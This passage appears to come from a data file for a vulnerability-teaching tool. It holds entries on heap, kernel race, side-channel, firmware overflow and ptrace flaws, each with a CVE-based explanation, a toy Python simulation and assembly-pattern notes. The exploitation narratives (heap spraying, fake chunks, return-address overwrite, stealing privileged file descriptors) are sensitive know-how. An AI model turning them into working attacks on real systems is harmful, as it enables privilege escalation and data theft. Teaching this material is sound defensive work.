    def free_chunk(self, bin_head):
        self.freed = 1
        self.fd = bin_head
        self.bk = bin_head
        return self.freed

class FakeChunk:
    def __init__(self, target_addr):
        self.size = 48
        self.data = 0
        self.fd = 0
        self.bk = target_addr
        self.crafted = 1

    def write_through_fake(self, payload):
        self.data = payload
        return self.data

class Allocator:
    def __init__(self, bin_addr):
        self.bin_addr = bin_addr
        self.last_alloc = 0
        self.corrupted = 0

    def smallbin_alloc(self, chunk):
        self.last_alloc = chunk.bk
        self.corrupted = 1
        return self.last_alloc

victim = SmallbinChunk(48, 100)
victim.free_chunk(4196352)
fake = FakeChunk(4217856)
fake.fd = 4196352
victim.bk = 4217856
alloc = Allocator(4196352)
alloc.smallbin_alloc(victim)
fake.write_through_fake(3735928559)
result = fake.data + alloc.last_alloc
print(result)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl stores the legitimate bk pointer during free_chunk; the attacker\'s movl overwrites victim.bk with the fake chunk address; smallbin_alloc\'s movl follows the corrupted bk and returns the fake address as last_alloc — addl in write_through_fake writes the attacker payload (0xDEADBEEF) through the fake chunk, simulating an arbitrary write to __malloc_hook or a saved return address',
    },
  },
  {
    id: 'sched-queue-leak',
    name: 'SCHEDULER QUEUE LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Sibling SMT thread infers secret data by measuring contention on shared CPU scheduler queues, leaking cryptographic keys without cache timing.',
    explanation:
      'Scheduler queue side channels (CWE-203 / CWE-1300) exploit microarchitectural resource sharing between ' +
      'simultaneous multithreading (SMT) sibling threads. Modern superscalar CPUs split execution among multiple ' +
      'ports (ALU, AGU, FP/SIMD), each fed by per-port scheduler queues. When both sibling threads issue operations ' +
      'targeting the same execution port, they contend for queue slots — the attacker\'s operation takes measurably ' +
      'longer when the victim\'s secret-dependent code occupies the same port. Unlike cache-based side channels, ' +
      'scheduler contention is not mitigated by cache partitioning, flushing, or constant-time memory access patterns. ' +
      'SQUIP (CVE-2021-46778) demonstrated that AMD Zen 1–3 CPUs expose per-port contention to sibling threads, ' +
      'enabling RSA key recovery by observing which ALU port the victim\'s modular exponentiation loop uses for each ' +
      'secret bit. ZENeath (MICRO 2026, AMD bulletin AMD-SB-7051) extended the attack to Zen 4–5, building a full ' +
      'covert channel via dispatch-stage timing that bypasses all deployed Spectre and MDS mitigations. ' +
      'CVE-2026-18448 (AMD-SB-7072) tracks AGESA firmware mitigations for transient scheduler contention. Intel CPUs ' +
      'with shared schedulers (Hyper-Threading on Alder Lake P-cores) are similarly vulnerable to PortSmash ' +
      '(CVE-2018-5407), which recovered P-384 ECDSA keys from OpenSSL. The only effective defense is disabling SMT ' +
      'entirely or ensuring all cryptographic code uses constant-time, constant-port execution paths. ' +
      'In the assembly, the victim\'s imull performs a secret-dependent multiply occupying the shared ALU port; the ' +
      'attacker\'s imull on the sibling thread experiences higher latency due to port contention — the timing delta ' +
      'measured by the subsequent cmpl reveals whether the victim executed the multiply branch, leaking one secret bit.',
    code:
`# CVE pattern: SMT scheduler queue contention leaks secret execution path
class VictimThread:
    def __init__(self, key_byte):
        self.key_byte = key_byte
        self.accumulator = 0
        self.rounds = 0

    def crypto_round(self):
        if self.key_byte > 128:
            self.accumulator = self.key_byte * self.key_byte
        else:
            self.accumulator = self.key_byte + 1
        self.rounds += 1
        return self.accumulator

class AttackerThread:
    def __init__(self, baseline):
        self.baseline = baseline
        self.measured = 0
        self.delta = 0
        self.leaked_bit = 0

    def probe_port(self, contention):
        self.measured = contention * 3
        self.delta = self.measured - self.baseline
        return self.delta

    def extract_bit(self, threshold):
        if self.delta > threshold:
            self.leaked_bit = 1
        return self.leaked_bit

victim = VictimThread(202)
victim.crypto_round()
spy = AttackerThread(100)
spy.probe_port(victim.accumulator)
spy.extract_bit(500)
result = spy.leaked_bit + spy.delta
print(result)
`,
    badAsm: {
      patterns: ['imull', 'cmpl'],
      description: 'imull in crypto_round performs a secret-dependent multiply that occupies the shared ALU scheduler queue; the attacker\'s imull in probe_port contends for the same execution port — cmpl in extract_bit compares the timing delta against a threshold, revealing whether the victim\'s secret key byte triggered the multiply path and leaking one bit per measurement without any cache access',
    },
  },
  {
    id: 'afd-sock-uaf',
    name: 'SOCKET DRIVER USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Concurrent socket operations race past a missing lock, freeing shared kernel state while another thread still references it.',
    explanation:
      'Kernel socket drivers manage per-connection state structures (buffers, file descriptors, reference counts) ' +
      'shared across threads. When a close IOCTL and a receive IOCTL execute concurrently on the same socket, ' +
      'the close path decrements the reference count and frees the socket buffer, but the receive path \u2014 already past ' +
      'its own reference check \u2014 still holds a stale pointer to the now-freed structure. The freed memory is reclaimed ' +
      'by the kernel slab allocator; an attacker who triggers a controlled allocation (via heap spray or slab ' +
      'grooming) can fill the freed slot with crafted data. When the stale receive path reads from the corrupted ' +
      'structure, it treats attacker-controlled bytes as function pointers or buffer addresses. ' +
      'CVE-2026-68820 is a critical use-after-free in Windows AFD.sys (Ancillary Function Driver for WinSock) caused ' +
      'by exactly this race: improper synchronization between concurrent socket operations allowed the Lazarus Group ' +
      'to escalate from user-mode to SYSTEM privileges, loading their FudModule rootkit to disable EDR visibility. ' +
      'The attack was part of Operation Dream Job, targeting defense contractors via fake recruiter outreach. ' +
      'Microsoft patched it in August 2026 Patch Tuesday; it was the third Windows kernel zero-day Lazarus burned ' +
      'to deploy FudModule since February 2024. Similar socket-layer UAFs include CVE-2021-22555 (Linux Netfilter ' +
      'setsockopt) and CVE-2023-3090 (Linux ipvlan). ' +
      'In the assembly, movl zeroes the buffer fields (simulating free), but subsequent movl and addl still read from ' +
      'the same stack offsets \u2014 the stale pointer dereference that gives the attacker control over execution flow.',
    code:
`# CVE pattern: socket close races with recv \u2014 stale pointer to freed state (CVE-2026-68820)
class SockBuf:
    def __init__(self, fd):
        self.fd = fd
        self.refcount = 1
        self.recv_buf = 4096
        self.send_buf = 2048
        self.flags = 0
        self.freed = 0

    def release(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.recv_buf = 0
            self.send_buf = 0
            self.fd = -1
            self.freed = 1
        return self.freed

    def recv_path(self):
        result = self.recv_buf + self.send_buf
        self.flags += 1
        return result

sock = SockBuf(7)
sock.release()
stale = sock.recv_path()
attacker_data = stale + sock.freed
print(attacker_data)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl zeroes recv_buf and send_buf fields during release (simulating free), but subsequent movl and addl in recv_path read from the same stack offsets \u2014 the kernel\u2019s stale pointer dereference reads attacker-controlled data sprayed into the freed slab slot, enabling a write-what-where primitive for SYSTEM escalation',
    },
  },
  {
    id: 'bpf-reuseport-race',
    name: 'BPF REUSEPORT USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Race condition in BPF reuseport frees a classic BPF filter program while packet-steering readers still dereference it, enabling local privilege escalation.',
    explanation:
      'The Linux kernel allows multiple sockets to share a port via SO_REUSEPORT and attach a classic BPF ' +
      '(cBPF) program to steer incoming packets to a specific socket in the group. When one socket closes ' +
      'and triggers setsockopt to detach the program, the kernel frees the sk_filter structure immediately. ' +
      'However, a concurrent UDP receive path on another CPU may already hold a pointer to that filter and be ' +
      'mid-execution of its BPF instructions. The freed memory returns to the SLUB allocator; an attacker who ' +
      'races a controlled slab allocation into the same slot overwrites the BPF instruction buffer with crafted ' +
      'data. When the stale reader resumes, it executes attacker-controlled BPF bytecode in kernel context, ' +
      'yielding arbitrary read/write primitives and full root escalation. ' +
      'CVE-2026-52910 is exactly this flaw: CISA added it to the Known Exploited Vulnerabilities catalog on ' +
      'December 9, 2026 (federal patch deadline December 12) after CrowdStrike documented LLM-assisted ' +
      'exploitation attempts in October 2026. The bug scores CVSS 7.8 and bypasses the ' +
      'kernel.unprivileged_bpf_disabled sysctl because it uses the classic BPF setsockopt path, not the ' +
      'bpf() syscall. The upstream fix defers freeing via call_rcu so all readers complete before the ' +
      'structure is reclaimed. Similar reuseport races include CVE-2023-6531 (io_uring file reference race) ' +
      'and earlier BPF verifier escapes like CVE-2021-3490. ' +
      'In the assembly, movl zeroes the filter fields during release (simulating kfree), but subsequent movl ' +
      'and addl in the stale reader still load from the same stack offsets — the freed slab slot that an ' +
      'attacker fills with fake BPF instructions for kernel-mode code execution.',
    code:
`# CVE pattern: BPF reuseport race — freed filter read by concurrent recv (CVE-2026-52910)
class BpfProg:
    def __init__(self, filter_id):
        self.filter_id = filter_id
        self.insn_count = 8
        self.refcount = 1
        self.freed = 0

    def release(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.insn_count = 0
            self.filter_id = 0
            self.freed = 1
        return self.freed

class ReuseportGroup:
    def __init__(self, port):
        self.port = port
        self.sock_count = 2
        self.prog_id = 0
        self.active = 1

    def attach_prog(self, prog):
        self.prog_id = prog.filter_id
        prog.refcount += 1
        return self.prog_id

    def detach_and_free(self, prog):
        self.prog_id = 0
        result = prog.release()
        return result

prog = BpfProg(42)
group = ReuseportGroup(8080)
group.attach_prog(prog)
prog.refcount -= 1

group.detach_and_free(prog)
stale_read = prog.insn_count + prog.filter_id
escalated = stale_read + prog.freed
print(escalated)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl zeroes insn_count and filter_id during release (simulating kfree of the sk_filter), but subsequent movl and addl in the stale receive path load from the same stack offsets — the freed SLUB slot now holds attacker-sprayed fake BPF bytecode, giving kernel-mode arbitrary read/write for root escalation',
    },
  },
  {
    id: 'memory-order-race',
    name: 'MEMORY ORDERING RACE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Missing memory barriers on weakly-ordered architectures let one CPU read a stale function pointer while another CPU has already set the ready flag, enabling code execution.',
    explanation:
      'On CPUs with weak memory ordering (ARM64, PowerPC, RISC-V), stores by one core can become visible ' +
      'to another core in a different order than program order. When kernel code sets a function pointer and ' +
      'then sets a ready flag without a store-release barrier, a second core may observe the flag as true while ' +
      'still reading the old (zero or stale) function pointer. If the pointer is null, the attacker maps page ' +
      'zero with shellcode; if stale, it may point into a freed slab the attacker controls. Either way the ' +
      'kernel dispatches through an attacker-chosen address, yielding arbitrary code execution in ring 0. ' +
      'CVE-2026-64588 is exactly this pattern: the Linux FUSE io_uring subsystem wrote ring->ready = 1 after ' +
      'storing fiq->ops without smp_store_release, so a concurrent CPU running fuse_uring_ready() could see ' +
      'ready == true while fiq->ops still held its pre-initialization value. The upstream fix (commit 46725a00) ' +
      'added store-release on the write side and load-acquire plus READ_ONCE on the read side. The CVSS vector ' +
      'is AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H and an unprivileged user can trigger it via a user-namespace ' +
      'FUSE mount. Related memory-ordering CVEs include CVE-2025-71159 (Btrfs refcount ordering race, missing ' +
      'barrier after lock removal) and CVE-2021-46921 (epoll atomic_cmpxchg_relaxed allowing a stale ovflist ' +
      'read). These bugs are invisible in C source yet clearly visible in assembly: the generated movl stores ' +
      'and loads execute in program order on x86 (which has strong ordering), but on ARM64 the str/ldr pair ' +
      'requires explicit dmb or stlr/ldar instructions. The absence of those barrier instructions in the ' +
      'disassembly is the smoking gun.',
    code:
`# CVE pattern: Memory ordering race — stale fptr via missing barrier (CVE-2026-64588)
class FuseRing:
    def __init__(self):
        self.ready = 0
        self.ops_ptr = 0
        self.queue_id = 0
        self.dispatched = 0

    def cpu0_store(self, ops_id):
        self.ops_ptr = ops_id
        # Missing smp_store_release here
        self.ready = 1
        return self.ready

    def cpu1_load(self, visible_ops):
        if self.ready == 1:
            # Missing smp_load_acquire: sees stale ops_ptr
            result = visible_ops
            self.dispatched += 1
            return result
        return 0

class Exploiter:
    def __init__(self):
        self.hijacked = 0
        self.rip_ctrl = 0
        self.escalated = 0

    def hijack_null_ptr(self, stale_val):
        if stale_val == 0:
            self.hijacked = 1
            self.rip_ctrl = 1
            self.escalated = self.hijacked + self.rip_ctrl
        return self.escalated

ring = FuseRing()
exploit = Exploiter()

ring.cpu0_store(99)

# Weak ordering: CPU 1 sees ready=1 but stale ops_ptr=0
stale_ptr = 0
call_result = ring.cpu1_load(stale_ptr)
escalated = exploit.hijack_null_ptr(call_result)
total = ring.dispatched + escalated + exploit.rip_ctrl
print(total)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores ops_ptr and then ready in program order, but on weakly-ordered architectures the second store (ready) can become globally visible before the first (ops_ptr) — a concurrent movl load on another core reads ready == 1 yet fetches the stale zero from the ops_ptr offset, dispatching through a null or attacker-mapped page for kernel code execution',
    },
  },
  {
    id: 'wlan-nan-overflow',
    name: 'WLAN NAN FRAME OVERFLOW',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Malformed Wi-Fi NAN Service Discovery frame with an oversized attribute length overflows a fixed stack buffer in WLAN firmware, enabling remote code execution over the air.',
    explanation:
      'Wi-Fi Neighbor Awareness Networking (NAN / Wi-Fi Aware) lets devices discover services on nearby peers ' +
      'before establishing a traditional Wi-Fi connection. The NAN Service Discovery Frame carries variable-length ' +
      'attributes — such as Device Capability Extended — whose length field the receiving firmware must validate ' +
      'before copying payload bytes into a fixed-size stack buffer. When the firmware blindly trusts the ' +
      'over-the-air length value and copies more bytes than the buffer can hold, the excess data overwrites the ' +
      'saved frame pointer and return address on the stack. Because firmware typically runs without ASLR, stack ' +
      'canaries, or W^X enforcement, an attacker who crafts a single NAN frame with an inflated length field gains ' +
      'direct control of the program counter on the baseband processor, achieving remote code execution with no ' +
      'user interaction and no authentication — the victim device only needs to have Wi-Fi Aware scanning enabled. ' +
      'CVE-2026-25289 (CVSS 9.6, Qualcomm August 2026 bulletin) is exactly this pattern: a stack-based buffer ' +
      'overflow (CWE-121) in the WLAN firmware NAN Service Discovery attribute parser affects chipsets including ' +
      'FastConnect 6200 and WSA88xx series. The attacker transmits a crafted NAN frame within radio range; the ' +
      'firmware memcpy overflows the stack buffer, overwrites the return address, and redirects execution to ' +
      'attacker-controlled shellcode embedded in the same frame. From the compromised baseband, the attacker can ' +
      'inject packets, intercept traffic, or pivot into the application processor via shared-memory DMA interfaces. ' +
      'Similar WLAN stack overflows include CVE-2026-25268 (HT40 channel-switch parsing, CVSS 9.6), CVE-2017-0561 ' +
      '(Broadcom BCM43xx wl_cfgnan_config_handler stack overflow), and CVE-2020-0069 (MediaTek WLAN command buffer ' +
      'overflow). These bugs are invisible at the C source level when the length check is simply absent, but the ' +
      'assembly tells the story: a fixed subl allocates the stack frame, a movl loads the attacker-controlled ' +
      'length, and the copy loop\'s addl increments past the frame boundary — no cmpl guard limits the iteration.',
    code:
`# CVE pattern: NAN frame attribute overflow — stack smash in WLAN firmware (CVE-2026-25289)
class NanAttribute:
    def __init__(self, attr_id, length, payload):
        self.attr_id = attr_id
        self.length = length
        self.payload = payload

class StackFrame:
    def __init__(self):
        self.buf_size = 64
        self.written = 0
        self.saved_fp = 1000
        self.ret_addr = 2000
        self.overflow = 0

    def copy_attr(self, attr_len, payload_val):
        i = 0
        while i < attr_len:
            self.written += 1
            if self.written > self.buf_size:
                # Overflow: corrupting saved frame pointer and return address
                self.overflow += 1
                if self.overflow == 1:
                    self.saved_fp = payload_val
                if self.overflow == 2:
                    self.ret_addr = payload_val
            i += 1
        return self.written

class Attacker:
    def __init__(self):
        self.shellcode_addr = 3735928559
        self.rce = 0
        self.pivoted = 0

    def check_hijack(self, ret_addr):
        if ret_addr == self.shellcode_addr:
            self.rce = 1
            self.pivoted = 1
        return self.rce

# Malformed NAN Service Discovery frame with inflated length
malicious_attr = NanAttribute(14, 68, 3735928559)

frame = StackFrame()
frame.copy_attr(malicious_attr.length, malicious_attr.payload)

attacker = Attacker()
result = attacker.check_hijack(frame.ret_addr)
total = frame.overflow + attacker.rce + attacker.pivoted
print(total)
`,
    badAsm: {
      patterns: ['subl', 'movl', 'addl', 'cmpl'],
      description: 'subl allocates a fixed 64-byte stack frame for the NAN attribute buffer, but the loop copies attacker-controlled length bytes: movl loads the over-the-air length, addl increments the write offset past the frame boundary with no cmpl guard, and subsequent movl writes overwrite the saved frame pointer and return address — the firmware jumps to the attacker\'s shellcode address on function return',
    },
  },
  {
    id: 'ptrace-dumpable-bypass',
    name: 'PTRACE DUMPABILITY BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Flawed dumpability check in __ptrace_may_access() lets an unprivileged user steal file descriptors from privileged processes via pidfd_getfd, achieving local root.',
    explanation:
      'Ptrace dumpability bypass (CWE-863 / CWE-269) exploits a logic flaw in the Linux kernel\'s ' +
      '__ptrace_may_access() function: when a privileged setuid process (like ssh-keysign or pkexec) drops ' +
      'credentials, the dumpable flag is set to SUID_DUMP_DISABLE — but the check is skipped when the target\'s ' +
      'mm struct is NULL during process teardown, or when the credential-transition logic fails to close the ' +
      'access window between privilege drop and dumpable-flag update. An unprivileged attacker uses pidfd_getfd(2) ' +
      '(added in Linux 5.6) to duplicate file descriptors from the privileged process while the access check is ' +
      'in the bypassed state — stealing open handles to /etc/shadow, SSH host private keys, or DBus sockets that ' +
      'grant arbitrary command execution as root. ' +
      'CVE-2026-46333 (Qualys TRU, disclosed May 2026) demonstrated four exploit chains on default installs: ' +
      'chage (reads /etc/shadow), ssh-keysign (steals host private keys), pkexec (arbitrary commands as root), and ' +
      'accounts-daemon (arbitrary commands as root via DBus) — all on Debian, Ubuntu, and Fedora. The flaw dates ' +
      'to Linux v4.10 era logic and remained exploitable for 12 years. Setting kernel.yama.ptrace_scope=2 blocks ' +
      'the pidfd_getfd() exploit path as a mitigation. ' +
      'In the assembly, movl zeroes the dumpable and mm_valid fields during drop_privs, but cmpl in may_access ' +
      'checks mm_valid == 0 and branches to the grant path instead of the deny path — the flawed logic treats a ' +
      'NULL mm as "access permitted" rather than "access denied"; addl in pidfd_getfd then combines the two stolen ' +
      'FD values without any secondary capability check.',
    code:
`# CVE pattern: ptrace dumpable check bypassed — privileged FDs stolen (CVE-2026-46333)
class PrivilegedProc:
    def __init__(self, uid, dumpable):
        self.uid = uid
        self.dumpable = dumpable
        self.fd_shadow = 3405691582
        self.fd_hostkey = 4196352
        self.mm_valid = 1

    def drop_privs(self):
        self.uid = 1000
        self.dumpable = 0
        self.mm_valid = 0
        return self.dumpable

class PtraceChecker:
    def __init__(self, yama_scope):
        self.yama_scope = yama_scope
        self.access_granted = 0
        self.checked = 0

    def may_access(self, proc):
        self.checked = 1
        if proc.mm_valid == 0:
            self.access_granted = 1
        elif proc.dumpable == 1:
            self.access_granted = 1
        return self.access_granted

class Attacker:
    def __init__(self):
        self.stolen_fd = 0
        self.escalated = 0

    def pidfd_getfd(self, proc, checker):
        if checker.access_granted == 1:
            self.stolen_fd = proc.fd_shadow + proc.fd_hostkey
            self.escalated = 1
        return self.stolen_fd

target = PrivilegedProc(0, 1)
target.drop_privs()
checker = PtraceChecker(0)
checker.may_access(target)
attacker = Attacker()
leaked = attacker.pidfd_getfd(target, checker)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl zeroes the dumpable and mm_valid fields during drop_privs; cmpl in may_access checks mm_valid == 0 and the branch grants access instead of denying it — the flawed logic treats a NULL mm as permitted; addl in pidfd_getfd combines the stolen FD values (0xCAFEBABE + 0x400800) without any secondary capability check, leaking /etc/shadow and host private keys to an unprivileged attacker',
    },
  },
  {
    id: 'abort-path-inversion',
    name: 'ABORT PATH LOGIC INVERSION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'An inverted condition in a transaction rollback path drops a reference it never took, draining an object\'s refcount until it is freed while still referenced — a use-after-free that yields local root.',
    explanation:
      'Abort path logic inversion (CWE-480 Use of Incorrect Operator, leading to CWE-416 Use After Free) arises in ' +
      'transactional kernel code where every "commit" step has a mirror-image "abort" step that must undo exactly what ' +
      'was done. Error and rollback paths are rarely exercised by normal workloads or tests, so a single flipped ' +
      'condition can survive for years: the abort handler releases a reference when the element is active instead of ' +
      'when it is inactive, so each failed transaction decrements the target\'s reference counter one extra time. ' +
      'Because the attacker controls how often a transaction fails, they can drive the counter to zero on demand. ' +
      'A later legitimate deletion then frees the object while another structure still holds a pointer to it. ' +
      'CVE-2026-23111 (Linux nf_tables, CWE-416, CVSS 7.8) is the defining example: an inverted activity check in ' +
      'the abort path of a failed nf_tables transaction let repeated aborts drain a chain\'s use counter while a ' +
      'catch-all set element\'s verdict still referenced that chain, so deleting the chain left a dangling pointer. ' +
      'The upstream fix (February 2026) removed one "!" character. Exodus Intelligence published a full root exploit ' +
      'in June 2026 with >99% reliability on Debian Bookworm/Trixie and Ubuntu 22.04/24.04, and FuzzingLabs ' +
      'independently reproduced it on RHEL 10. It is reachable by unprivileged users through user namespaces, so ' +
      'restricting unprivileged user namespaces blocks the known exploit path until the kernel is patched. The attacker ' +
      'reclaims the freed chain slot with sprayed data and gains control of what the dangling verdict pointer reads. ' +
      'In the assembly, cmpl in abort_should_put compares elem_active against 1 and the branch falls through to the ' +
      'put path for an active element — the inverted sense of the intended check; Chain_put\'s movl loads use, ' +
      'leal -1 decrements it and movl stores it back with no underflow guard; cmpl in destroy sees use == 0 and ' +
      'frees the chain, and eval_verdict\'s movl then returns the attacker-sprayed rule_ptr through the stale reference.',
    code:
`# CVE pattern: inverted check in nf_tables abort path drains chain refcount (CVE-2026-23111)
class Chain:
    def __init__(self, handle):
        self.handle = handle
        self.use = 2
        self.freed = 0
        self.rule_ptr = 4198400

    def put(self):
        self.use -= 1
        return self.use

    def destroy(self):
        if self.use == 0:
            self.freed = 1
            self.rule_ptr = 0
        return self.freed

class CatchallElem:
    def __init__(self, chain_handle):
        self.chain_handle = chain_handle
        self.active = 1

class Transaction:
    def __init__(self):
        self.aborts = 0

    def abort_should_put(self, elem_active):
        self.aborts += 1
        if elem_active == 1:
            return 1
        return 0

def eval_verdict(active, elem_handle, chain_handle, rule_ptr):
    if active == 1 and elem_handle == chain_handle:
        return rule_ptr
    return 0

chain = Chain(7)
elem = CatchallElem(7)
txn = Transaction()
for i in range(2):
    if txn.abort_should_put(elem.active) == 1:
        chain.put()
chain.destroy()
spray = 3735928559
if chain.freed == 1:
    chain.rule_ptr = spray
target = eval_verdict(elem.active, elem.chain_handle, chain.handle, chain.rule_ptr)
print(target)
`,
    badAsm: {
      patterns: ['cmpl', 'leal', 'movl'],
      description: 'cmpl in abort_should_put tests elem_active == 1 and the branch takes the put path for an active element — the inverted condition; leal -1 in Chain_put decrements the use counter with no underflow or ownership check, and two aborts drain it to zero; cmpl in destroy frees the chain while the catch-all element still references it, and movl in eval_verdict returns the sprayed 0xDEADBEEF rule pointer through the dangling reference',
    },
  },
  {
    id: 'tc-action-race-uaf',
    name: 'TC ACTION RACE UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A race between traffic-control filter creation and deletion frees an action object while it is still being bound to a new filter, yielding a use-after-free that grants local root.',
    explanation:
      'Traffic-control action race UAF (CWE-416 Use After Free via CWE-362 Race Condition) occurs in the Linux ' +
      'kernel\'s net/sched act_api subsystem, which manages packet-classification actions attached to tc filters. ' +
      'When a NEWTFILTER netlink request runs concurrently with a DELFILTER request targeting the same action, the ' +
      'deletion path calls tcf_action_cleanup and decrements the action\'s refcount to zero — freeing the underlying ' +
      'tcf_common structure — while the creation path is still mid-way through tcf_action_init_1, about to bind the ' +
      'now-freed action to the new filter. The creation path then writes into the freed slab object, corrupting ' +
      'whatever has been reallocated in its place. CVE-2026-53264 (Linux net/sched, CWE-416, CVSS 7.8) is the ' +
      'canonical instance: it affects kernels from 4.14 through 6.18.35 and 7.0.12. The fix adds a per-action mutex ' +
      'in act_api.c and act_api.h that serializes bind and cleanup, closing the race window entirely. Exploitation ' +
      'requires CAP_NET_ADMIN inside a user namespace, which unprivileged users can obtain on default Ubuntu and ' +
      'Fedora installations via unshare. A working root exploit targeting CentOS Stream 9 was published alongside ' +
      'the disclosure, and Feedly flagged the CVE as exploited in the wild. The attacker sprays replacement objects ' +
      'into the freed slab slot and gains an arbitrary-write primitive through the stale action pointer. In the ' +
      'assembly, movl in action_get increments refcnt without an atomic guard while a concurrent subl in action_put ' +
      'decrements it; cmpl tests refcnt against zero and the branch enters cleanup_action which zeroes the structure ' +
      'via movl stores; the racing movl in bind_action then writes tcfa_action into the freed slot, corrupting the ' +
      'replacement object and giving the attacker control of a kernel function pointer.',
    code:
`# CVE pattern: tc filter create/delete race frees action mid-bind (CVE-2026-53264)
class TcAction:
    def __init__(self, index):
        self.index = index
        self.refcnt = 1
        self.tcfa_action = 0
        self.freed = 0
        self.data = 1094795585

    def get(self):
        self.refcnt += 1
        return self.refcnt

    def put(self):
        self.refcnt -= 1
        if self.refcnt == 0:
            self.freed = 1
            self.data = 0
        return self.refcnt

class TcFilter:
    def __init__(self, handle):
        self.handle = handle
        self.action_ref = 0
        self.bound = 0

def tc_new_filter(filt, act):
    act.get()
    filt.action_ref = act.index
    return 1

def tc_del_filter(filt, act):
    if filt.action_ref == act.index:
        act.put()
        filt.action_ref = 0
    return 1

def tc_bind_action(filt, act):
    if act.freed == 0:
        act.tcfa_action = 1
        filt.bound = 1
    return act.data

act = TcAction(42)
filt_a = TcFilter(1)
filt_b = TcFilter(2)
tc_new_filter(filt_a, act)
tc_new_filter(filt_b, act)
tc_del_filter(filt_a, act)
tc_del_filter(filt_b, act)
spray = 3735928559
if act.freed == 1:
    act.data = spray
result = tc_bind_action(filt_a, act)
print(result)
`,
    badAsm: {
      patterns: ['movl', 'subl', 'cmpl'],
      description: 'movl in action_get loads and increments refcnt without an atomic guard; subl in the concurrent action_put decrements refcnt and cmpl tests it against zero — the branch enters cleanup_action which zeroes the structure with movl stores; the racing movl in bind_action then writes tcfa_action into the freed slab slot, corrupting the replacement object and yielding an arbitrary kernel write primitive through the stale action pointer',
    },
  },
  {
    id: 'af-packet-hdr-race',
    name: 'AF_PACKET HDR RACE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A race between raw packet transmission and network device reconfiguration causes an out-of-bounds heap write when the kernel copies a header using a stale, larger length into a buffer sized for the new, smaller header.',
    explanation:
      'AF_PACKET header-length race (CWE-787 Out-of-Bounds Write via CWE-362 Race Condition) occurs in the Linux ' +
      'kernel\'s AF_PACKET socket subsystem, which allows user-space programs to send and receive raw network frames. ' +
      'When packet_snd() begins transmitting a frame it reads the network device\'s hard_header_len field to determine ' +
      'how many bytes of link-layer header to copy from user space into the socket buffer. If a concurrent thread ' +
      'reconfigures the network device — for example by changing the encapsulation mode or toggling a tunnel — the ' +
      'hard_header_len value can shrink between the moment packet_snd() snapshots it for the copy length and the moment ' +
      'the kernel allocates the skb using the now-smaller current value. The copy operation then uses the original, ' +
      'larger length, writing past the end of the undersized buffer and corrupting adjacent slab objects on the kernel ' +
      'heap. CVE-2026-74582 (Linux AF_PACKET, CWE-787, CVSS 7.8) is the canonical instance: it affects kernels through ' +
      '7.2-rc6 and was fixed in upstream commit 03390aa by snapshotting hard_header_len under the device lock at the ' +
      'start of packet_snd() so allocation and copy use a consistent value. A local attacker with CAP_NET_RAW — ' +
      'obtainable via user namespaces on default Ubuntu and Fedora installations — triggers the race by simultaneously ' +
      'sending raw packets on an AF_PACKET socket and toggling the device configuration in a tight loop, achieving a ' +
      'controlled heap overwrite that corrupts a function pointer in a neighboring kernel structure and yields arbitrary ' +
      'code execution as root. In the assembly, movl loads hard_header_len into a register at the start of packet_snd; ' +
      'a concurrent movl from the reconfiguration path stores a smaller value to the same device field; the subsequent ' +
      'rep movsb in the copy path uses the stale, larger ecx count, writing past the allocated buffer boundary and ' +
      'corrupting whatever the allocator placed adjacent in the slab.',
    code:
`# CVE pattern: AF_PACKET hard_header_len race during send (CVE-2026-74582)
class NetDevice:
    def __init__(self, hdr_len):
        self.hard_header_len = hdr_len
        self.mtu = 1500

    def reconfigure(self, new_len):
        self.hard_header_len = new_len
        return self.hard_header_len

class SkBuff:
    def __init__(self, size):
        self.size = size
        self.written = 0
        self.overflow = 0

    def copy_from_user(self, length):
        self.written = length
        if length > self.size:
            self.overflow = length - self.size
        return self.written

def packet_snd(dev, user_len):
    hdr_len = dev.hard_header_len
    dev.reconfigure(6)
    alloc_sz = dev.hard_header_len + user_len
    skb = SkBuff(alloc_sz)
    skb.copy_from_user(hdr_len + user_len)
    return skb.overflow

dev = NetDevice(14)
oob = packet_snd(dev, 64)
if oob > 0:
    print(oob)
spray = 3735928559
dev.hard_header_len = 14
print(spray)
`,
    badAsm: {
      patterns: ['movl', 'rep movsb', 'cmpl'],
      description: 'movl loads hard_header_len into a register at the start of packet_snd to size the header copy; a concurrent movl from the device reconfiguration path stores a smaller value to the same device field; the subsequent rep movsb in the copy path uses the stale larger ecx count and cmpl against the buffer boundary is never reached — the copy writes past the allocated skb buffer and corrupts adjacent slab objects with attacker-controlled data',
    },
  },
  {
    id: 'unchecked-return',
    name: 'UNCHECKED RETURN VALUE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Security-critical function returns an error code that the caller ignores, allowing execution to continue with a NULL-derived or invalid pointer.',
    explanation:
      'Unchecked return value (CWE-252) occurs when a function that can fail — returning NULL, 0, or an error ' +
      'code — is called without testing its result. The caller proceeds as though the operation succeeded, using ' +
      'the error sentinel (typically 0 / NULL) as a valid pointer or buffer size. In kernel code, an unchecked ' +
      'kmalloc returns NULL; the next dereference writes to address 0x0, which on systems without mmap_min_addr ' +
      'an attacker has mapped with shellcode — turning a simple missing check into full code execution. ' +
      'CVE-2025-37785 (Linux kernel ICMP) is a critical example: skb_put() returned NULL when the socket buffer ' +
      'lacked space, but the caller dereferenced the result unconditionally, causing a null-pointer dereference ' +
      'exploitable for denial of service or — on older kernels — ring-0 code execution via page-zero mapping. ' +
